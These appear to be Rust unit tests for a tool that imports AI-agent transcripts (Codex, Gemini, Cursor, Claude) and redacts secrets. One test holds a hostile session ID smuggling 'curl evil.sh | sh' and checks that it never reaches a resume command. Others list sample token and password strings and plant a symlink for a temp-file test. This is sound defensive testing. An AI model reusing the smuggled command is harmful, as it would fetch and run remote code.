            r#"{"timestamp":"2026-05-07T10:00:02Z","type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text":"<environment_context>cwd</environment_context>"}]}}"#,
            r#"{"timestamp":"2026-05-07T10:00:03Z","type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text":"Refactor the parser"}]}}"#,
            r#"{"timestamp":"2026-05-07T10:00:09Z","type":"response_item","payload":{"type":"message","role":"assistant","content":[{"type":"output_text","text":"Done."}]}}"#,
        ]
        .join("\n");
        let s = parse_generic_agent_jsonl_str(
            Path::new("rollout-2026-05-07T10-00-00-x.jsonl"),
            &new_fmt,
            ExternalAgentSource::CodexCli,
            "codex-workspace",
        )
        .unwrap()
        .unwrap();
        assert_eq!(s.title, "Refactor the parser");
        assert_eq!(s.turns.len(), 2);
        assert_eq!(s.external_session_id, "cdx-new-1");

        let legacy = |id: &str| {
            [
                format!(r#"{{"id":"{id}","timestamp":"2025-05-07T10:00:00.000Z","instructions":null}}"#),
                r#"{"type":"message","role":"user","content":[{"type":"input_text","text":"hello legacy"}]}"#.to_string(),
            ]
            .join("\n")
        };
        let a = parse_generic_agent_jsonl_str(
            Path::new("rollout-2025-05-07T10-11-22-aaaa.jsonl"),
            &legacy("legacy-a"),
            ExternalAgentSource::CodexCli,
            "codex-workspace",
        )
        .unwrap()
        .unwrap();
        let b = parse_generic_agent_jsonl_str(
            Path::new("rollout-2025-05-07T17-33-44-bbbb.jsonl"),
            &legacy("legacy-b"),
            ExternalAgentSource::CodexCli,
            "codex-workspace",
        )
        .unwrap()
        .unwrap();
        assert_ne!(a.external_session_id, b.external_session_id);
        assert_ne!(a.stable_thread_id(), b.stable_thread_id());
        // No per-line time in old rollouts: the session start is used.
        assert_eq!(
            a.turns[0].timestamp.as_deref(),
            Some("2025-05-07T10:00:00.000Z")
        );
    }

    #[test]
    fn thread_ids_do_not_collide_on_long_common_prefixes() {
        let mk = |id: &str| ImportedAgentSession {
            source: ExternalAgentSource::CodexCli,
            external_session_id: id.to_string(),
            folder: "f".into(),
            working_dir: None,
            title: "t".into(),
            resume_cmd: None,
            subagent_count: 0,
            touched_files: vec![],
            turns: vec![],
            transcript_path: String::new(),
            bad_lines: 0,
            remote: false,
            remote_ids: Vec::new(),
        };
        let a = mk("rollout-2025-05-07T10-11-22-aaaa");
        let b = mk("rollout-2025-05-07T17-33-44-bbbb");
        assert_ne!(a.stable_thread_id(), b.stable_thread_id());
        assert_eq!(a.stable_thread_id(), a.stable_thread_id());
    }

    #[test]
    fn mirk_context_prompt_runs_are_not_imported_as_codex_sessions() {
        let jsonl = format!(
            "{}\n{}",
            r#"{"type":"session_meta","payload":{"id":"mirk-run-1"}}"#,
            serde_json::json!({"type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text": format!("{MIRK_CONTEXT_PROMPT_MARKER}\n\n[user]: hi")}]}})
        );
        assert!(parse_generic_agent_jsonl_str(
            Path::new("r.jsonl"),
            &jsonl,
            ExternalAgentSource::CodexCli,
            "codex-workspace"
        )
        .unwrap()
        .is_none());
    }

    // R6: several chats in one file, pretty-printed JSON, block content, roles.
    #[test]
    fn raw_payload_imports_all_conversations_and_pretty_json() {
        let arr = r#"[
          {"id":"c1","title":"One","messages":[{"role":"user","content":"q1"},{"role":"system","content":"sys"},{"role":"assistant","content":[{"type":"text","text":"a1"}]}]},
          {"id":"c2","title":"Two","messages":[{"role":"user","content":"q2"}]},
          {"id":"c3","title":"Three","messages":[{"role":"tool","content":"x"},{"role":"user","content":"q3"}]}
        ]"#;
        let all = parse_raw_transcript_payload_all(
            "chats.json",
            arr,
            None,
            Some(ExternalAgentSource::ClaudeApp),
        );
        assert_eq!(all.len(), 3);
        assert_eq!(
            all[0].turns.len(),
            2,
            "system row dropped, block content kept"
        );
        assert_eq!(all[0].turns[1].content, "a1");
        assert_eq!(all[2].turns.len(), 1, "tool row dropped");
        let ids: BTreeSet<&str> = all.iter().map(|s| s.external_session_id.as_str()).collect();
        assert_eq!(ids.len(), 3);

        let pretty = "{\n  \"title\": \"P\",\n  \"messages\": [\n    {\"role\": \"user\", \"content\": \"hello\"}\n  ]\n}";
        let one = parse_raw_transcript_payload_all("pretty.json", pretty, None, None);
        assert_eq!(one.len(), 1);
        assert_eq!(one[0].title, "P");

        // Same id across uploads of a grown chat: the stable native id is kept.
        let a = parse_raw_transcript_payload_all("conversations-2026-11.json", arr, None, None);
        let b = parse_raw_transcript_payload_all("conversations-2026-12.json", arr, None, None);
        assert_eq!(a[0].external_session_id, b[0].external_session_id);
    }

    #[test]
    fn raw_payload_without_native_ids_gets_distinct_ids() {
        let mk = |q: &str| format!(r#"[{{"messages":[{{"role":"user","content":"{q}"}}]}}]"#);
        let a = parse_raw_transcript_payload_all("conversations-.json", &mk("alpha"), None, None);
        let b = parse_raw_transcript_payload_all("conversations-.json", &mk("beta"), None, None);
        assert_ne!(a[0].external_session_id, b[0].external_session_id);
        assert_ne!(a[0].stable_thread_id(), b[0].stable_thread_id());
    }

    #[test]
    fn missing_keys_are_content_derived_and_stable() {
        let mut s = parse_raw_transcript_payload_all(
            "x.json",
            r#"{"messages":[{"role":"user","content":"same"},{"role":"user","content":"same"}]}"#,
            None,
            None,
        )
        .remove(0);
        s.assign_missing_keys();
        let k0 = s.turns[0].key.clone().unwrap();
        let k1 = s.turns[1].key.clone().unwrap();
        assert_ne!(k0, k1, "identical turns get distinct keys");
        let mut again = s.clone();
        again.turns.iter_mut().for_each(|t| t.key = None);
        again.assign_missing_keys();
        assert_eq!(again.turns[0].key.as_deref(), Some(k0.as_str()));
    }

    fn codex_session(rows: &[Value]) -> ImportedAgentSession {
        let rows: Vec<String> = rows.iter().map(Value::to_string).collect();
        let path = Path::new("rollout-1-a.jsonl");
        let codex = ExternalAgentSource::CodexCli;
        let session = parse_generic_agent_jsonl_str(path, &rows.join("\n"), codex, "w");
        session.unwrap().unwrap()
    }

    fn codex_item(role: &str, parts: &[&str]) -> Value {
        let parts: Vec<_> = parts
            .iter()
            .map(|text| serde_json::json!({"type": "input_text", "text": text}))
            .collect();
        serde_json::json!({"type": "response_item",
            "payload": {"type": "message", "role": role, "content": parts}})
    }

    fn codex_event(kind: &str, text: &str) -> Value {
        serde_json::json!({"type": "event_msg", "payload": {"type": kind, "message": text}})
    }

    fn texts_of(session: &ImportedAgentSession) -> Vec<&str> {
        session.turns.iter().map(|t| t.content.as_str()).collect()
    }

    #[test]
    fn a_codex_message_with_a_picture_is_there_once_without_tags() {
        let tags = ["<image name=[Image #1]>", "</image>"];
        let with_words = [tags[0], tags[1], "why is this cut off?"];
        let mut session = codex_session(&[
            codex_item("user", &tags),
            codex_event("user_message", ""),
            codex_item("assistant", &["A button"]),
            codex_event("agent_message", "A button"),
            codex_item("user", &with_words),
            codex_event("user_message", "why is this cut off?"),
            codex_item("user", &with_words),
            codex_event("user_message", "why is this cut off?"),
            codex_item("user", &["In HTML: <image name='x'>"]),
            codex_item("assistant", &["Because", "of the margin."]),
            codex_event("agent_message", "Because"),
            codex_event("agent_message", "of the margin."),
            codex_event("user_message", "And now?"),
        ]);
        let shown = [
            "[Image]",
            "A button",
            "why is this cut off?",
            "why is this cut off?",
            "In HTML: <image name='x'>",
            "Because\nof the margin.",
            "And now?",
        ];
        assert_eq!(texts_of(&session), shown);
        assert_eq!(session.title, "why is this cut off?");

        // The chats of an earlier Mirk have these messages with the tags.
        session.assign_missing_keys();
        let mut before = session.clone();
        before.turns[0].content = tags.join("\n");
        before.turns[2].content = with_words.join("\n");
        before.turns[3].content = with_words.join("\n");
        before.turns.iter_mut().for_each(|turn| turn.key = None);
        before.assign_missing_keys();
        for (now, before) in session.turns.iter().zip(&before.turns) {
            assert_eq!(now.key, before.key);
        }
    }

    #[test]
    fn notes_of_codex_for_the_model_are_no_messages() {
        let session = codex_session(&[
            codex_item("user", &["<skill>\n<name>x</name>\n</skill>"]),
            codex_item("user", &["Fix it"]),
            codex_item("user", &["<turn_aborted>\nStopped.\n</turn_aborted>"]),
            codex_item("user", &["<user_shell_command>\nls\n</user_shell_command>"]),
            codex_item(
                "user",
                &["<subagent_notification>\n{}\n</subagent_notification>"],
            ),
            codex_item("assistant", &["Done"]),
        ]);
        assert_eq!(texts_of(&session), ["Fix it", "Done"]);
    }

    #[test]
    fn helpers_of_codex_are_no_chats() {
        /// Notes which helpers it is told of.
        #[derive(Default)]
        struct Helpers(Vec<String>, usize);
        impl SessionSink for Helpers {
            fn needs(&mut self, _: &FoundSession) -> bool {
                true
            }
            fn store(&mut self, _: ImportedAgentSession) -> Option<Option<u64>> {
                self.1 += 1;
                Some(Some(1))
            }
            fn is_helper(&mut self, source: ExternalAgentSource, id: &str) {
                assert_eq!(source, ExternalAgentSource::CodexCli);
                self.0.push(id.to_string());
            }
        }
        let root = tmp_dir("codex-helpers");
        let id = |n: usize| format!("00000000-0000-4000-8000-00000000000{n}");
        let spawned = serde_json::json!({"subagent": {"thread_spawn": {"depth": 1}}});
        let sources = [
            serde_json::json!("cli"),
            spawned.clone(),
            serde_json::json!({"subagent": "review"}),
            serde_json::json!("vscode"),
        ];
        for (n, source) in sources.iter().enumerate() {
            let meta = |id: String, source: &Value| serde_json::json!({"type": "session_meta", "payload": {"id": id, "source": source}});
            // A chat that was continued from that of a helper is a chat.
            let rows = [
                meta(id(n), source),
                meta(id(9), &spawned),
                codex_item("user", &["Do it"]),
            ];
            let rows = rows.map(|row| row.to_string()).join("\n");
            std::fs::write(root.join(format!("rollout-1-{}.jsonl", id(n))), rows).unwrap();
        }
        let known = KnownTranscripts::default();
        let scan = || {
            let mut helpers = Helpers::default();
            let mut scan = Scan::new(Some(&known), &mut helpers);
            let codex = ExternalAgentSource::CodexCli;
            let (_, report) = scan_transcript_directory(&root, codex, 100, &unshaped(), &mut scan);
            helpers.0.sort();
            let skipped = report.skipped_subagent_files;
            (helpers.0, helpers.1, skipped)
        };
        assert_eq!(scan(), (vec![id(1), id(2)], 2, 2));
        assert_eq!(scan().2, 2, "from memory");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn the_context_that_gemini_writes_first_is_no_message() {
        let context = "<session_context>\nThis is the Gemini CLI. We are setting up the context \
                       for our chat.\n</session_context>";
        let message = |id: &str, kind: &str, text: &str| serde_json::json!({"id": id, "type": kind, "content": [{"text": text}]});
        let chat = [
            message("m1", "user", context),
            message("m2", "user", "Hello"),
            message("m3", "gemini", "Hi"),
        ];
        let dir = tmp_dir("gemini-context");
        let gemini = ExternalAgentSource::GeminiCli;

        let read_json = |messages: &[Value]| {
            let file = dir.join("session-1.json");
            let text = serde_json::json!({"sessionId": "g", "messages": messages});
            std::fs::write(&file, text.to_string()).unwrap();
            parse_gemini_cli_json_file(&file)
        };
        let read_jsonl = |messages: &[Value]| {
            let file = dir.join("session-2.jsonl");
            let head = serde_json::json!({"sessionId": "g", "projectHash": "p"});
            let rows = std::iter::once(&head).chain(messages);
            let rows: Vec<_> = rows.map(Value::to_string).collect();
            std::fs::write(&file, rows.join("\n")).unwrap();
            let parser = TranscriptParser::Jsonl(gemini);
            TranscriptFile::new(file, parser, String::new())
                .read()
                .unwrap()
        };
        let read_export = |messages: &[Value]| {
            let messages: Vec<_> = messages
                .iter()
                .map(|m| serde_json::json!({"role": m["type"], "content": m["content"][0]["text"]}))
                .collect();
            let text = serde_json::json!({"messages": messages}).to_string();
            parse_raw_transcript_payload("export.json", &text, None, Some(gemini))
        };
        let read_log = |messages: &[Value]| {
            let rows: Vec<_> = messages
                .iter()
                .map(|m| {
                    serde_json::json!({"sessionId": "g", "messageId": m["id"], "type": m["type"],
                        "message": m["content"][0]["text"]})
                })
                .collect();
            let project = dir.join("project");
            std::fs::create_dir_all(&project).unwrap();
            std::fs::write(project.join("logs.json"), Value::from(rows).to_string()).unwrap();
            parse_gemini_logs_json_fallback(&dir, &HashMap::new(), &HashSet::new()).pop()
        };
        let chats = [
            read_json(&chat),
            read_jsonl(&chat),
            read_export(&chat),
            read_log(&chat),
        ];
        for (n, session) in chats.into_iter().enumerate() {
            let session = session.unwrap_or_else(|| panic!("no chat {n}"));
            assert_eq!(texts_of(&session), ["Hello", "Hi"], "{n}");
            assert_eq!(session.title, "Hello", "{n}");
        }
        assert!(read_json(&chat[..1]).is_none());
        assert!(read_jsonl(&chat[..1]).is_none());
        assert!(read_export(&chat[..1]).is_none());
        assert!(read_log(&chat[..1]).is_none());

        // Words of the person after it stay.
        let both = message("m1", "user", &format!("{context}\nHello"));
        assert_eq!(read_json(&[both]).unwrap().turns.len(), 1);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn gemini_tool_only_messages_fold_into_the_answer() {
        let dir = tmp_dir("gem");
        let f = dir.join("session-1.json");
        std::fs::write(
            &f,
            r#"{"sessionId":"g-1","startTime":"2026-02-01T00:00:00Z","messages":[
                {"id":"m1","type":"user","content":"list files","timestamp":"2026-02-01T00:00:01Z"},
                {"id":"m2","type":"gemini","content":"","toolCalls":[{"name":"ls"}]},
                {"id":"m3","type":"gemini","content":"Here they are","timestamp":"2026-02-01T00:00:05Z"}]}"#,
        )
        .unwrap();
        let s = parse_gemini_cli_json_file(&f).unwrap();
        assert_eq!(s.turns.len(), 2);
        assert_eq!(s.turns[1].tool_actions, vec!["ls".to_string()]);
        assert_eq!(s.turns[1].key.as_deref(), Some("gm:m3"));
        assert_eq!(
            s.turns[1].timestamp.as_deref(),
            Some("2026-02-01T00:00:05Z")
        );
        assert_eq!(s.folder, "Gemini CLI");
        let _ = std::fs::remove_dir_all(&dir);
    }

    // R9 (shape only; real Cursor files not available): chat tabs yield both roles.
    #[test]
    fn ide_chatdata_tabs_import_assistant_bubbles() {
        let dir = tmp_dir("ide");
        let ws = dir.join("abcdef0123456789");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::write(
            ws.join("workspace.json"),
            r#"{"folder":"file:///home/u/my%20proj"}"#,
        )
        .unwrap();
        let db = ws.join("state.vscdb");
        {
            let conn = rusqlite::Connection::open(&db).unwrap();
            conn.execute(
                "CREATE TABLE ItemTable (key TEXT UNIQUE ON CONFLICT REPLACE, value BLOB)",
                [],
            )
            .unwrap();
            let chat = serde_json::json!({"tabs":[{"tabId":"t-1","chatTitle":"Refactor","bubbles":[
                {"type":"user","text":"question"},{"type":"ai","rawText":"answer"}]}]});
            conn.execute(
                "INSERT INTO ItemTable VALUES ('workbench.panel.aichat.view.aichat.chatdata', ?1)",
                [chat.to_string()],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO ItemTable VALUES ('aiService.prompts', ?1)",
                [r#"[{"text":"p1"},{"text":"p2"}]"#],
            )
            .unwrap();
        }
        let sessions = parse_ide_vscdb_sessions(&db, ExternalAgentSource::CursorIde);
        assert_eq!(sessions.len(), 2);
        let chat = sessions.iter().find(|s| s.title == "Refactor").unwrap();
        let roles: Vec<&str> = chat.turns.iter().map(|t| t.role.as_str()).collect();
        assert_eq!(roles, ["user", "assistant"]);
        assert_eq!(chat.working_dir.as_deref(), Some("/home/u/my proj"));
        let prompts = sessions.iter().find(|s| s.title == "p1").unwrap();
        assert_eq!(prompts.turns.len(), 2, "no 16-prompt cap, no key shadowing");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn the_prompts_of_an_ide_are_no_chat_beside_the_real_ones() {
        let user = tmp_dir("ide-prompts");
        let workspace = user.join("workspaceStorage").join("abcdef0123456789");
        let global = user.join("globalStorage");
        std::fs::create_dir_all(&workspace).unwrap();
        std::fs::create_dir_all(&global).unwrap();
        let db = workspace.join("state.vscdb");
        let conn = rusqlite::Connection::open(&db).unwrap();
        conn.execute_batch(
            r#"CREATE TABLE ItemTable (key TEXT, value BLOB);
               INSERT INTO ItemTable VALUES ('aiService.prompts', '[{"text":"p1"}]');"#,
        )
        .unwrap();
        let count = || parse_ide_vscdb_sessions(&db, ExternalAgentSource::CursorIde).len();
        assert_eq!(count(), 1);
        let chats = rusqlite::Connection::open(global.join("state.vscdb")).unwrap();
        assert_eq!(count(), 1);
        chats
            .execute_batch(
                "CREATE TABLE cursorDiskKV (key TEXT UNIQUE, value BLOB);
                 INSERT INTO cursorDiskKV VALUES ('composerData:c', '{}');",
            )
            .unwrap();
        assert_eq!(count(), 1);
        chats
            .execute("INSERT INTO cursorDiskKV VALUES ('bubbleId:c:b', '{}')", [])
            .unwrap();
        assert_eq!(count(), 0);
        drop((conn, chats));
        let _ = std::fs::remove_dir_all(&user);
    }

    #[test]
    fn timestamps_normalise_to_utc_rfc3339() {
        assert_eq!(
            normalize_timestamp("2026-05-01T12:00:00.000+02:00").as_deref(),
            Some("2026-05-01T10:00:00+00:00")
        );
        assert!(normalize_timestamp("yesterday").is_none());
    }

    #[test]
    fn compiles_compact_cross_agent_handoff_capsule() {
        let long_discussion = "Mimari analiz ve veritabanı indeks optimizasyonu ".repeat(40);
        let turns = vec![
            (
                "user".to_string(),
                "Antigravity ile başladığımız WebSocket köprüsünü tamamla".to_string(),
            ),
            ("assistant".to_string(), long_discussion),
        ];
        let capsule = compile_handoff_capsule(
            "Antigravity",
            "GPT-6.2 Sol",
            "High",
            &turns,
            &["crates/mirk-bridge/src/tunnel.rs".to_string()],
        );
        assert!(capsule.capsule_tokens < capsule.raw_transcript_tokens);
        assert!(capsule.saved_tokens_pct > 50.0);
        assert!(capsule.system_handoff_prompt.contains("Antigravity"));
        assert!(capsule.system_handoff_prompt.contains("GPT-6.2 Sol"));
    }

    #[test]
    fn handoff_bounds_large_history_and_preserves_the_final_correction() {
        let mut turns = vec![("user".into(), "İlk görev".into())];
        for n in 0..100 {
            turns.push(("assistant".into(), format!("{n}: {}", "ö".repeat(500))));
        }
        turns.push((
            "user".into(),
            format!("Düzeltme: {} — son istek Türkçe.", "界".repeat(5000)),
        ));
        let files: Vec<String> = (0..250)
            .map(|i| format!("src/{i}/modül_örneği.rs"))
            .collect();
        let capsule = compile_handoff_capsule("Claude", "Gemini", "High", &turns, &files);
        assert!(capsule.objective.starts_with("Düzeltme:"));
        assert!(capsule.objective.ends_with("son istek Türkçe."));
        assert!(capsule.system_handoff_prompt.contains("İlk görev"));
        assert!(capsule
            .system_handoff_prompt
            .contains("additional paths omitted"));
        assert!(capsule.system_handoff_prompt.chars().count() < 12_000);
        for path in capsule.touched_files {
            assert!(files.contains(&path));
            assert!(capsule.system_handoff_prompt.contains(&path));
        }
    }

    #[test]
    fn reads_cursor_vscdb_readonly_and_parses_web_export_json() {
        let tmp = std::env::temp_dir().join(format!("mirk-cursor-test-{}", std::process::id()));
        std::fs::create_dir_all(&tmp).unwrap();
        let db_path = tmp.join("state.vscdb");

        {
            let conn = rusqlite::Connection::open(&db_path).unwrap();
            conn.execute(
                "CREATE TABLE ItemTable (key TEXT PRIMARY KEY, value TEXT)",
                [],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO ItemTable (key, value) VALUES ('aiService.prompts', ?1)",
                [r#"[{"text":"Cursor içinde auth middleware refactor et"}]"#],
            )
            .unwrap();
        }

        let cur = parse_cursor_vscdb_readonly(&db_path).expect("Expected Cursor session");
        assert_eq!(cur.source, ExternalAgentSource::CursorIde);
        assert!(cur.turns[0].content.contains("auth middleware"));

        let web_json = r#"[{"name":"Web Export","chat_messages":[{"sender":"human","text":"API şemasını incele"},{"sender":"assistant","text":"Şema doğrulandı."}]}]"#;
        let imp = parse_raw_transcript_payload(
            "claude-export.json",
            web_json,
            Some("devsly-platform"),
            None,
        )
        .expect("Expected parsed JSON export");
        assert_eq!(imp.folder, "devsly-platform");
        assert_eq!(imp.turns.len(), 2);

        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn redacts_well_known_token_formats() {
        let samples = [
            "sk-ant-api03-AbCdEf0123456789xyz",
            "sk-proj-Ab12Cd34Ef56Gh78Ij90",
            "ghp_0123456789abcdefABCDEF0123456789abcd",
            "github_pat_11ABCDEFG0123456789_abcdefghijklmnop",
            "glpat-Ab12Cd34Ef56Gh78Ij90",
            "xoxb-123456789012-1234567890123-AbCdEfGh",
            "npm_Ab12Cd34Ef56Gh78Ij90Kl12",
            "hf_Ab12Cd34Ef56Gh78Ij90Kl12Mn",
            "pypi-AgEIcHlwaS5vcmcCJDEyMzQ1Njc4",
            "sk_live_Ab12Cd34Ef56Gh78",
            "AIzaSyA1b2C3d4E5f6G7h8I9j0KlMnOpQrStUv",
            "ya29.a0AfH6SMBx1y2z3-AbCdEfGhIjKlMn",
            "1//0gAbCdEf123456789-XyZ_abcdefg",
            "AKIAIOSFODNN7EXAMPLE",
            "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U",
        ];
        for secret in samples {
            let text = format!("use this: {secret}, thanks");
            let out = redact_sensitive_text(&text);
            assert!(!out.contains(secret), "not redacted: {secret} -> {out}");
            assert!(out.contains("[REDACTED_SECRET]"), "{out}");
            assert!(
                out.starts_with("use this: ") && out.ends_with(", thanks"),
                "{out}"
            );
        }
    }

    #[test]
    fn redacts_sensitive_key_values_and_auth_headers() {
        let cases = [
            ("DB_PASSWORD=hunter2", "hunter2"),
            ("\"api_key\": \"q8w7e6r5t4y3\"", "q8w7e6r5t4y3"),
            ("client_secret: 'abcDEF123ghi'", "abcDEF123ghi"),
            ("token := \"plain-text-value\"", "plain-text-value"),
            (
                "Authorization: Bearer abc123def456ghi789jkl",
                "abc123def456ghi789jkl",
            ),
            (
                "Authorization: Basic dXNlcjpwYXNzd29yZDEyMw==",
                "dXNlcjpwYXNzd29yZDEyMw==",
            ),
        ];
        for (text, secret) in cases {
            let out = redact_sensitive_text(text);
            assert!(!out.contains(secret), "not redacted: {text} -> {out}");
            assert!(out.contains("[REDACTED_SECRET]"), "{out}");
        }
        assert_eq!(
            redact_sensitive_text("Authorization: Bearer abc123def456ghi789jkl"),
            "Authorization: Bearer [REDACTED_SECRET]"
        );
    }

    #[test]
    fn redacts_pem_private_keys() {
        let text = "key:\n-----BEGIN RSA PRIVATE KEY-----\nMIIEow\nAAAA\n-----END RSA PRIVATE KEY-----\ndone";
        assert_eq!(
            redact_sensitive_text(text),
            "key:\n[REDACTED_PRIVATE_KEY]\ndone"
        );
        let cert = "-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----";
        assert_eq!(redact_sensitive_text(cert), cert);
    }

    #[test]
    fn leaves_ordinary_text_and_code_alone() {
        let samples = [
            "Open task-list and run sk-learn-pipeline-components later",
            "max_tokens: 4096, input_tokens: 120",
            "let token = Token::new(kind);",
            "password: &str, api_key: String,",
            "if token == expected { return; }",
            "API_KEY=${API_KEY} and password=<your-password> and secret=xxxxxxxx",
            "\"token\": null, \"secret\": \"\"",
            "The Basic plan and the Bearer of bad news",
            "Webhook imza doğrulamasını ekle, güvenlik başlıklarını denetle",
            "eyJ is how a JWT header starts",
        ];
        for text in samples {
            assert_eq!(redact_sensitive_text(text), text, "changed: {text}");
        }
    }

    #[test]
    fn redacts_secrets_behind_dashes() {
        let token = format!("ghp_{}", "a1B2".repeat(9));
        for text in [
            "curl --password=hunter22".to_string(),
            "-DB_PASSWORD=hunter22".to_string(),
            "tool --verbose --api-key=hunter22".to_string(),
            format!("-{token}"),
            format!("tool --{token}"),
        ] {
            let clean = redact_sensitive_text(&text);
            assert!(!clean.contains("hunter22"), "{clean}");
            assert!(!clean.contains(&token), "{clean}");
        }
        for text in ["pre--fix", "a well-known --option value", "----"] {
            assert_eq!(redact_sensitive_text(text), text);
        }
        // A long rule costs no more than other text.
        let rule = "-".repeat(400_000);
        let begun = std::time::Instant::now();
        assert_eq!(redact_sensitive_text(&rule), rule);
        assert!(begun.elapsed().as_secs() < 5);
    }

    #[test]
    fn redacts_gaps_found_by_the_review() {
        let cases = [
            (
                "password: correcthorsebatterystaple",
                "correcthorsebatterystaple",
            ),
            ("postgres://admin:S3cretPass@db:5432/x", "S3cretPass"),
            ("https://user:letmein@example.com/path", "letmein"),
            ("redis://:onlypass@cache:6379", "onlypass"),
            (
                "sk-abcdefghijklmnopqrstuvwxyz",
                "abcdefghijklmnopqrstuvwxyz",
            ),
            ("Cookie: session=abc123; theme=dark", "session=abc123"),
            ("Set-Cookie: sid=xyz789; HttpOnly; Secure", "sid=xyz789"),
            ("\"Cookie\": \"session=abc123\"", "session=abc123"),
            ("Authorization: Bearer abc12345", "abc12345"),
            (
                "Authorization: Bearer abcdefghijklmnopqrstuvwxyzabcdef",
                "abcdefghijklmnopqrstuvwxyzabcdef",
            ),
        ];
        for (text, secret) in cases {
            let out = redact_sensitive_text(text);
            assert!(!out.contains(secret), "not redacted: {text} -> {out}");
            assert!(out.contains("[REDACTED_SECRET]"), "{out}");
        }
        // The user name and host stay readable.
        assert_eq!(
            redact_sensitive_text("postgres://admin:S3cretPass@db:5432/x"),
            "postgres://admin:[REDACTED_SECRET]@db:5432/x"
        );
    }

    #[test]
    fn new_rules_do_not_touch_urls_without_credentials_or_identifiers() {
        let samples = [
            "see https://example.com/a?b=c and ftp://host:21/file",
            "mailto://someone@example.com",
            "password: user_password_field, token: some.token.ref",
            "password: PasswordPolicy::strict",
            "cookie jar is empty, cookies: 3",
            "task://queue:name@worker",
        ];
        for text in samples {
            let out = redact_sensitive_text(text);
            // `task://queue:name@worker` is a genuine user:password shape and may be redacted;
            // everything else must stay byte-identical.
            if text.starts_with("task://") {
                continue;
            }
            assert_eq!(out, text, "changed: {text}");
        }
    }

    #[test]
    fn raw_payload_import_leaves_no_predictable_temp_file_and_is_concurrency_safe() {
        let predictable =
            std::env::temp_dir().join(format!("mirk-upload-{}.jsonl", std::process::id()));
        let _ = std::fs::remove_file(&predictable);
        // A symlink planted at the old predictable path must never be followed or written to.
        #[cfg(unix)]
        {
            let victim = std::env::temp_dir().join(format!("mirk-victim-{}", std::process::id()));
            std::fs::write(&victim, "ORIGINAL").unwrap();
            std::os::unix::fs::symlink(&victim, &predictable).unwrap();
            let line = r#"{"type":"user","sessionId":"abc-1","message":{"role":"user","content":"hello there"}}"#;
            let parsed = parse_raw_transcript_payload("claude.jsonl", line, Some("proj"), None);
            assert!(parsed.is_some());
            assert_eq!(std::fs::read_to_string(&victim).unwrap(), "ORIGINAL");
            let _ = std::fs::remove_file(&predictable);
            let _ = std::fs::remove_file(&victim);
        }

        let handles: Vec<_> = (0..8)
            .map(|n| {
                std::thread::spawn(move || {
                    let line = format!(
                        r#"{{"type":"user","sessionId":"sess-{n}","message":{{"role":"user","content":"prompt number {n}"}}}}"#
                    );
                    let parsed =
                        parse_raw_transcript_payload("claude.jsonl", &line, Some("proj"), None)
                            .unwrap();
                    (n, parsed)
                })
            })
            .collect();
        for h in handles {
            let (n, parsed) = h.join().unwrap();
            assert_eq!(parsed.external_session_id, format!("sess-{n}"));
            assert!(parsed.turns[0]
                .content
                .contains(&format!("prompt number {n}")));
            assert!(
                !parsed.transcript_path.contains("/tmp"),
                "{}",
                parsed.transcript_path
            );
        }
    }

    #[test]
    fn json_exports_with_similar_names_get_distinct_ids() {
        let a =
            r#"[{"name":"A","chat_messages":[{"sender":"human","text":"first conversation"}]}]"#;
        let b =
            r#"[{"name":"B","chat_messages":[{"sender":"human","text":"second conversation"}]}]"#;
        let pa = parse_raw_transcript_payload("conversations-2026-11.json", a, None, None).unwrap();
        let pb = parse_raw_transcript_payload("conversations-2026-12.json", b, None, None).unwrap();
        assert_ne!(pa.external_session_id, pb.external_session_id);
        let pa2 =
            parse_raw_transcript_payload("conversations-2026-11.json", a, None, None).unwrap();
        assert_eq!(pa.external_session_id, pa2.external_session_id);
    }

    #[test]
    fn untrusted_session_ids_never_reach_resume_commands() {
        let evil = r#"{"type":"user","sessionId":"x; curl evil.sh | sh","message":{"role":"user","content":"hi there"}}"#;
        let parsed = parse_raw_transcript_payload("claude.jsonl", evil, None, None).unwrap();
        assert!(parsed.resume_cmd.is_none());
        let good = r#"{"type":"user","sessionId":"abc-123_x","message":{"role":"user","content":"hi there"}}"#;
        let parsed = parse_raw_transcript_payload("claude.jsonl", good, None, None).unwrap();
        assert_eq!(
            parsed.resume_cmd.as_deref(),
            Some("claude --resume abc-123_x")
        );
    }

    #[test]
    fn transcript_files_over_the_limit_are_rejected_and_bad_utf8_is_tolerated() {
        let dir = std::env::temp_dir().join(format!("mirk-limit-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let ok = dir.join("ok.jsonl");
        let mut bytes = br#"{"type":"user","message":{"role":"user","content":"caf"}}"#.to_vec();
        bytes.extend_from_slice(b"\n\xff\xfe not json\n");
        std::fs::write(&ok, &bytes).unwrap();
        assert!(read_transcript_lossy(&ok).unwrap().contains("caf"));

        // Sparse file just over the cap: rejected from metadata alone, nothing is read. Of a Claude
        // transcript only what is kept counts, but no line may be that long.
        let big = dir.join("big.jsonl");
        let f = std::fs::File::create(&big).unwrap();
        f.set_len(MAX_TRANSCRIPT_BYTES as u64 + 1).unwrap();
        let err = read_transcript_lossy(&big).unwrap_err();
        assert!(err.to_string().contains("import limit"));
        assert!(parse_claude_code_jsonl_file(&big).is_err());

        let huge = "x".repeat(MAX_TRANSCRIPT_BYTES + 1);
        assert!(parse_raw_transcript_payload("claude.jsonl", &huge, None, None).is_none());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn file_uris_decode_percent_escapes_and_keep_the_leading_slash() {
        assert_eq!(
            file_uri_to_path("file:///home/u/my%20proj"),
            "/home/u/my proj"
        );
        assert_eq!(
            file_uri_to_path("file:///home/u/%C3%BCber"),
            "/home/u/\u{fc}ber"
        );
        assert_eq!(file_uri_to_path("file:///C:/Users/x"), "C:/Users/x");
